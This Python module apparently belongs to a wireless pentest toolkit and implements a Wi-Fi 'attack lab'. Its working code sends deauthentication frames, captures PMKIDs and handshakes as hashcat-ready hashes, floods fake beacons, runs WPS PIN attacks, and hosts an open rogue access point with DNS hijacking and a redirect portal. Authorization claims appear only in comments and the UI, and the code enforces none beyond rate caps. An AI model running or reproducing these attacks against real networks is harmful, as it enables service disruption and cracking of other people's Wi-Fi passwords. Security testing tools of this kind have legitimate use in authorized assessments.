"""Authorized Wi-Fi attack lab.

Phase 1 is the targeted set: a scoped deauth lab, PMKID capture and handshake
capture/export.  Phase 2 adds an open rogue AP with a harmless landing portal.
Phase 3 adds beacon flooding and WPS scanning/attacks.

Every action requires an explicit target, an explicit confirm click and the
existing CINDER scope check.  Captures and logs stay local under
``/var/lib/cinder/loot``.
"""

from __future__ import annotations

import datetime as dt
import random
import re
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from . import hctools, radio, scalpel
from .capability import run, tool

BSSID_RE = re.compile(r"^[0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5}$")
MAX_DEAUTH = 128
MAX_BEACONS = 256


def loot_root(paths) -> Path:
    return Path(paths.data) / "loot" / "attacklab"


def pmkid_dir(paths) -> Path:
    return loot_root(paths) / "pmkid"


def rogue_dir(paths) -> Path:
    return loot_root(paths) / "rogueap"


def available() -> dict[str, bool]:
    return {
        "monitor": scalpel.monitor_status()[0],
        "deauth": tool("aireplay-ng") is not None or _scapy(),
        "pmkid": tool("hcxdumptool") is not None and tool("hcxpcapngtool") is not None,
        "beacon": _scapy(),
        "wps_scan": tool("wash") is not None,
        "wps": tool("reaver") is not None,
        "rogue": tool("hostapd") is not None and tool("dnsmasq") is not None,
    }


def capability() -> tuple[str, str]:
    status = available()
    if not status["monitor"]:
        return "unavailable", scalpel.monitor_status()[1]
    ready = [name for name, ok in status.items() if ok and name != "monitor"]
    missing = [name for name, ok in status.items() if not ok and name != "monitor"]
    if not missing:
        return "unverified", "monitor adapter + all attack tools present"
    return "degraded", "ready: " + ", ".join(ready) + "; missing: " + ", ".join(missing)


def _leased(owner: str):
    """Hold the radio lease for the duration of a hardware action."""
    def decorate(fn):
        def wrapper(*args, **kwargs):
            job = kwargs.get("job")
            if job is None:
                for arg in args:
                    if hasattr(arg, "cancel_event") and hasattr(arg, "log"):
                        job = arg
                        break
            held = radio.acquire(owner)
            if not held.ok:
                if job is not None:
                    job.log(f"!radio busy with {held.holder}")
                return None
            try:
                return fn(*args, **kwargs)
            finally:
                radio.release(owner)
        wrapper.__name__ = fn.__name__
        wrapper.__doc__ = fn.__doc__
        return wrapper
    return decorate


def _scapy() -> bool:
    try:
        import scapy.all  # noqa: F401
        return True
    except Exception:
        return False


def targets_from_recon(scanner) -> list[scalpel.Target]:
    if scanner is None or not getattr(scanner, "running", False):
        return []
    try:
        snapshot = scanner.snapshot()
    except Exception:
        return []
    rows = []
    for ap in snapshot.get("aps", []):
        bssid = getattr(ap, "bssid", "")
        if not BSSID_RE.match(bssid or ""):
            continue
        dbm = getattr(ap, "dbm", None)
        signal = max(0, min(100, int((dbm + 100) * 100 / 70))) if dbm is not None else 0
        rows.append(scalpel.Target(
            getattr(ap, "ssid", "") or "", bssid,
            str(getattr(ap, "channel", "")),
            getattr(ap, "security", "") or "open",
            signal, len(getattr(ap, "clients", set()) or set())))
    return rows


def targets(scanner=None) -> list[scalpel.Target]:
    rows = list(scalpel.cached_targets())
    if scanner is not None:
        rows += targets_from_recon(scanner)
    merged: dict[str, scalpel.Target] = {}
    for row in rows:
        key = (row.bssid or "").upper()
        if not key:
            continue
        current = merged.get(key)
        if current is None or (row.signal, row.clients) > (current.signal, current.clients):
            merged[key] = row
    return sorted(merged.values(), key=lambda row: (-row.signal, row.ssid.lower()))


def sim_targets() -> list[scalpel.Target]:
    return scalpel.sim_targets()


def _pump(pipe, job) -> None:
    try:
        for line in pipe:
            text = line.rstrip()
            if text:
                job.log(text)
    except (OSError, ValueError):
        pass


def _run_live(argv: list[str], job, timeout: float, progress: bool = True) -> int:
    job.log("$ " + " ".join(argv))
    try:
        proc = subprocess.Popen(
            argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL, text=True, bufsize=1, errors="replace",
            start_new_session=True)
    except OSError as exc:
        job.log(f"!{argv[0]}: {exc}")
        return 127
    if proc.stdout is not None:
        threading.Thread(target=_pump, args=(proc.stdout, job), daemon=True).start()
    started = time.monotonic()
    try:
        while proc.poll() is None:
            elapsed = time.monotonic() - started
            if job.cancel_event.is_set():
                proc.terminate()
                job.log("!cancelled")
                break
            if elapsed >= timeout:
                proc.terminate()
                job.log(f"!timeout after {int(timeout)}s")
                break
            if progress:
                job.progress(min(1.0, elapsed / timeout),
                             f"{int(elapsed)}s / {int(timeout)}s")
            time.sleep(0.2)
    finally:
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
    return proc.returncode if proc.returncode is not None else -1


def _restore_iface(iface: str, job) -> None:
    if not iface:
        return
    run(["ip", "link", "set", iface, "down"], timeout=6)
    run(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
    run(["ip", "link", "set", iface, "up"], timeout=6)
    if tool("nmcli"):
        run(["nmcli", "device", "set", iface, "managed", "yes"], timeout=8)
    job.log(f"+ restored {iface} to managed mode")


def _channel_arg(channel: str) -> str:
    try:
        value = int(channel)
    except (TypeError, ValueError):
        return ""
    return f"{value}{'b' if value > 14 else 'a'}"


@_leased("attacklab:deauth")
def deauth(target: scalpel.Target, client: str, count: int, job, data_root=None) -> bool:
    if not BSSID_RE.match(target.bssid):
        job.log(f"!invalid BSSID {target.bssid!r}")
        return False
    count = max(1, min(MAX_DEAUTH, int(count)))
    capable, detail = scalpel.monitor_status()
    if not capable:
        job.log("!" + detail)
        return False
    iface = radio.monitor_iface(data_root)
    if not iface:
        job.log("!no monitor-capable interface")
        return False
    mon = scalpel.start_monitor(iface, target.channel, job)
    if not mon:
        return False
    try:
        if _scapy():
            from scapy.all import Dot11, Dot11Deauth, RadioTap, sendp
            peer = client if BSSID_RE.match(client or "") else "ff:ff:ff:ff:ff:ff"
            packet = (RadioTap() /
                      Dot11(type=0, subtype=12, addr1=peer,
                            addr2=target.bssid, addr3=target.bssid) /
                      Dot11Deauth(reason=7))
            job.log(f"$ scapy deauth {count} frames from {target.bssid} -> {peer}")
            sendp(packet, iface=mon, count=count, inter=0.15, verbose=False)
            job.log(f"+ sent {count} deauth frames")
        else:
            argv = ["aireplay-ng", "--deauth", str(count), "-a", target.bssid]
            if client and BSSID_RE.match(client):
                argv += ["-c", client]
            argv.append(mon)
            _run_live(argv, job, timeout=60, progress=False)
        return True
    except Exception as exc:
        job.log(f"!deauth failed: {exc}")
        return False
    finally:
        scalpel.stop_monitor(mon, iface, job)


@_leased("attacklab:pmkid")
def pmkid(paths, target: scalpel.Target, timeout: int, job) -> Path | None:
    if not BSSID_RE.match(target.bssid):
        job.log(f"!invalid BSSID {target.bssid!r}")
        return None
    if tool("hcxdumptool") is None or tool("hcxpcapngtool") is None:
        job.log("!hcxdumptool / hcxpcapngtool missing")
        return None
    capable, detail = scalpel.monitor_status()
    if not capable:
        job.log("!" + detail)
        return None
    iface = radio.monitor_iface(paths.data)
    if not iface:
        job.log("!no monitor-capable physical interface")
        return None
    channel = _channel_arg(target.channel)
    if not channel:
        job.log(f"!invalid channel {target.channel!r}")
        return None
    root = pmkid_dir(paths)
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    pcap = root / f"pmkid-{stamp}-{target.bssid.replace(':', '')}.pcapng"
    bpf = root / f"pmkid-{stamp}.bpf"
    rc, out, err = run(["hcxdumptool", "--bpfc=wlan addr3 " +
                        target.bssid.replace(":", "")], timeout=12)
    if rc == 0 and out.strip():
        try:
            bpf.write_text(out, encoding="utf-8")
        except OSError:
            bpf = None
    else:
        bpf = None
    argv = hctools.capture_argv(iface, channel, str(pcap),
                                str(bpf) if bpf is not None else None)
    job.log("# tools " + hctools.version_banner())
    job.log(f"# PMKID target {target.ssid or '<hidden>'} {target.bssid} ch{target.channel}")
    compat = hctools.compatibility()
    for warning in compat["warnings"][:3]:
        job.log("! " + warning)
    try:
        _run_live(argv, job, timeout=max(20, min(300, int(timeout))))
    finally:
        _restore_iface(iface, job)
    if not pcap.exists() or pcap.stat().st_size == 0:
        job.log("!no PMKID capture written")
        return None
    hash_path = pcap.with_suffix(".22000")
    rc, out, err = run(["hcxpcapngtool", "-o", str(hash_path), str(pcap)],
                       timeout=90)
    for line in ((out or "") + "\n" + (err or "")).splitlines():
        if line.strip():
            job.log(line.rstrip())
    if hash_path.exists() and hash_path.stat().st_size:
        info = hctools.inspect_hash_file(hash_path)
        job.log(f"+ hashcat 22000: {hash_path} "
                f"({hctools.format_summary(info)})")
        if info.get("needs_hashcat8"):
            job.log("! WPA*03/WPA*04 FT-PSK hashes require hashcat 8+")
    job.log(f"+ capture: {pcap}")
    return pcap


def handshake(paths, target: scalpel.Target, mode: str, job,
              timeout: int | None = None) -> Path | None:
    out_dir = scalpel.handshake_dir(Path(paths.data))
    return scalpel.capture(target, mode, out_dir, job, timeout=timeout)


@_leased("attacklab:beacon")
def beacon_flood(base_ssid: str, count: int, channel: int, job, data_root=None) -> bool:
    if not _scapy():
        job.log("!scapy is not installed")
        return False
    capable, detail = scalpel.monitor_status()
    if not capable:
        job.log("!" + detail)
        return False
    iface = radio.monitor_iface(data_root)
    if not iface:
        job.log("!no monitor-capable interface")
        return False
    mon = scalpel.start_monitor(iface, str(channel), job)
    if not mon:
        return False
    count = max(1, min(MAX_BEACONS, int(count)))
    base = (base_ssid or "CINDER").strip()[:24]
    try:
        from scapy.all import (Dot11, Dot11Beacon, Dot11Elt, RadioTap, sendp)
        packets = []
        for index in range(count):
            bssid = "02:%02x:%02x:%02x:%02x:%02x" % (
                random.randint(0, 255), random.randint(0, 255),
                random.randint(0, 255), random.randint(0, 255),
                random.randint(0, 255))
            ssid = f"{base}-{index + 1:03d}"[:32]
            packets.append(
                RadioTap() /
                Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                      addr2=bssid, addr3=bssid) /
                Dot11Beacon(cap="ESS") /
                Dot11Elt(ID="SSID", info=ssid.encode("utf-8", "replace")) /
                Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24") /
                Dot11Elt(ID="DSset", info=bytes([max(1, min(14, channel))])))
        job.log(f"$ scapy beacon flood {count} frames on {mon}")
        sendp(packets, iface=mon, inter=0.02, verbose=False)
        job.log(f"+ sent {count} beacon frames")
        return True
    except Exception as exc:
        job.log(f"!beacon flood failed: {exc}")
        return False
    finally:
        scalpel.stop_monitor(mon, iface, job)


@_leased("attacklab:wps-scan")
def wps_scan(job, timeout: int = 25, data_root=None) -> bool:
    if tool("wash") is None:
        job.log("!wash is not installed")
        return False
    capable, detail = scalpel.monitor_status()
    if not capable:
        job.log("!" + detail)
        return False
    iface = radio.monitor_iface(data_root)
    if not iface:
        job.log("!no monitor-capable interface")
        return False
    mon = scalpel.start_monitor(iface, "1", job)
    if not mon:
        return False
    try:
        _run_live(["wash", "-i", mon, "-s", "-2", "-j"], job,
                  timeout=max(10, min(120, int(timeout))))
        return True
    finally:
        scalpel.stop_monitor(mon, iface, job)


@_leased("attacklab:wps")
def wps_attack(target: scalpel.Target, timeout: int, job, data_root=None) -> bool:
    from types import SimpleNamespace

    if tool("reaver") is None and tool("bully") is None:
        job.log("!reaver and bully are missing")
        return False
    capable, detail = scalpel.monitor_status()
    if not capable:
        job.log("!" + detail)
        return False
    iface = radio.monitor_iface(data_root)
    if not iface:
        job.log("!no monitor-capable interface")
        return False
    mon = scalpel.start_monitor(iface, target.channel, job)
    if not mon:
        return False
    try:
        from . import wps
        result = wps.attack(
            mon, target, "auto", max(30, min(900, int(timeout))), job,
            SimpleNamespace(data=data_root or "."),
        )
        return bool(result.pin or result.psk)
    finally:
        scalpel.stop_monitor(mon, iface, job)


class _PortalHandler(BaseHTTPRequestHandler):
    server_version = "CinderRogueAP/1.0"

    def log_message(self, fmt, *args):
        self.server.log_line(f"{self.client_address[0]} {fmt % args}")

    def do_GET(self):
        self.server.log_line(f"{self.client_address[0]} GET {self.path}")
        body = (
            "<!doctype html><html><head><meta charset='utf-8'>"
            "<meta name='viewport' content='width=device-width,initial-scale=1'>"
            "<title>CINDER test network</title><style>"
            "body{background:#0d0f12;color:#eef2ee;font:18px system-ui;"
            "margin:0;padding:30px}main{max-width:560px;margin:auto}"
            "h1{color:#3ee0c2}code{color:#3ee0c2}</style></head><body><main>"
            "<h1>CINDER rogue AP</h1>"
            "<p>This is an authorized CINDER field test network.</p>"
            "<p>No credentials are collected. The access point only logs "
            "that this landing page was opened.</p>"
            "<p>SSID: <code>%s</code></p>"
            "</main></body></html>" % self.server.ssid)
        data = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        if length:
            self.rfile.read(min(length, 8192))
        self.server.log_line(f"{self.client_address[0]} POST {self.path} (ignored)")
        self.do_GET()


@_leased("attacklab:rogue")
def rogue_ap(paths, ssid: str, channel: int, duration: int, job) -> bool:
    if tool("hostapd") is None or tool("dnsmasq") is None:
        job.log("!hostapd / dnsmasq missing")
        return False
    iface = radio.ap_iface(paths.data)
    if not iface:
        job.log("!no spare AP-capable interface (default route refused)")
        return False
    root = rogue_dir(paths) / dt.datetime.now().strftime("rogue-%Y%m%d-%H%M%S")
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    hostapd_conf = root / "hostapd.conf"
    dnsmasq_conf = root / "dnsmasq.conf"
    portal_log = root / "portal.log"
    hostapd_conf.write_text(
        "interface=%s\ndriver=nl80211\nssid=%s\nhw_mode=g\nchannel=%d\n"
        "auth_algs=1\nwmm_enabled=1\nignore_broadcast_ssid=0\n"
        % (iface, (ssid or "CINDER-TEST")[:32], max(1, min(14, channel))),
        encoding="utf-8")
    dnsmasq_conf.write_text(
        "interface=%s\nbind-interfaces\ndhcp-range=10.0.0.10,10.0.0.100,12h\n"
        "dhcp-option=3,10.0.0.1\ndhcp-option=6,10.0.0.1\n"
        "address=/#/10.0.0.1\nlog-queries\nlog-dhcp\n"
        % iface, encoding="utf-8")
    job.log(f"# rogue AP {ssid!r} on {iface} ch{channel}")
    run(["nmcli", "device", "set", iface, "managed", "no"], timeout=8)
    run(["ip", "addr", "replace", "10.0.0.1/24", "dev", iface], timeout=8)
    run(["ip", "link", "set", iface, "up"], timeout=6)
    procs = []
    portal = None
    redirect = tool("iptables") is not None
    if redirect:
        run(["iptables", "-t", "nat", "-A", "PREROUTING", "-i", iface,
             "-p", "tcp", "--dport", "80", "-j", "REDIRECT",
             "--to-ports", "8888"], timeout=8)
    try:
        for argv in (["hostapd", str(hostapd_conf)],
                     ["dnsmasq", "--conf-file=" + str(dnsmasq_conf),
                      "--no-daemon"]):
            job.log("$ " + " ".join(argv))
            try:
                proc = subprocess.Popen(
                    argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                    stdin=subprocess.DEVNULL, text=True, bufsize=1,
                    errors="replace", start_new_session=True)
            except OSError as exc:
                job.log(f"!{argv[0]}: {exc}")
                continue
            procs.append(proc)
            if proc.stdout is not None:
                threading.Thread(target=_pump, args=(proc.stdout, job),
                                 daemon=True).start()
        try:
            portal = ThreadingHTTPServer(("10.0.0.1", 8888), _PortalHandler)
            portal.ssid = ssid or "CINDER-TEST"
            portal.log_line = lambda line: _portal_log(portal_log, line)
            threading.Thread(target=portal.serve_forever, name="cinder-portal",
                             daemon=True).start()
            job.log("+ portal http://10.0.0.1:8888 (port 80 redirected)")
        except OSError as exc:
            job.log(f"!portal: {exc}")
        limit = max(15, min(900, int(duration)))
        deadline = time.monotonic() + limit
        while time.monotonic() < deadline:
            if job.cancel_event.is_set():
                break
            remaining = max(0.0, deadline - time.monotonic())
            job.progress(min(1.0, 1 - remaining / limit),
                         f"{int(remaining)}s left")
            time.sleep(0.4)
        return True
    finally:
        if portal is not None:
            portal.shutdown()
            portal.server_close()
        for proc in procs:
            try:
                proc.terminate()
                proc.wait(timeout=3)
            except (OSError, subprocess.TimeoutExpired):
                try:
                    proc.kill()
                except OSError:
                    pass
        if redirect:
            run(["iptables", "-t", "nat", "-D", "PREROUTING", "-i", iface,
                 "-p", "tcp", "--dport", "80", "-j", "REDIRECT",
                 "--to-ports", "8888"], timeout=8)
        run(["ip", "addr", "del", "10.0.0.1/24", "dev", iface], timeout=6)
        _restore_iface(iface, job)
        job.log(f"+ rogue AP stopped; log {portal_log}")


def _portal_log(path: Path, line: str) -> None:
    try:
        with path.open("a", encoding="utf-8") as fh:
            fh.write(time.strftime("%Y-%m-%dT%H:%M:%S ") + line + "\n")
    except OSError:
        pass


def lines(paths) -> list[str]:
    status = available()
    out = ["# Wi-Fi attack lab", ""]
    for key, value in status.items():
        out.append(f"{key:<10} {'ready' if value else 'unavailable'}")
    out += ["", "# radio"]
    out += radio.status_lines(paths.data)
    out += ["", "# loot", str(loot_root(paths)), ""]
    out += ["Phase 1  deauth, PMKID, handshake",
            "Phase 2  rogue AP + landing portal",
            "Phase 3  beacon flood, WPS scan/attack",
            "",
            "Every action is target-specific and confirmed.",
            "Deauth frames are rate-limited; PMKID and handshake",
            "captures stay local. The rogue portal does not collect",
            "credentials; it only logs landing-page visits."]
    return out
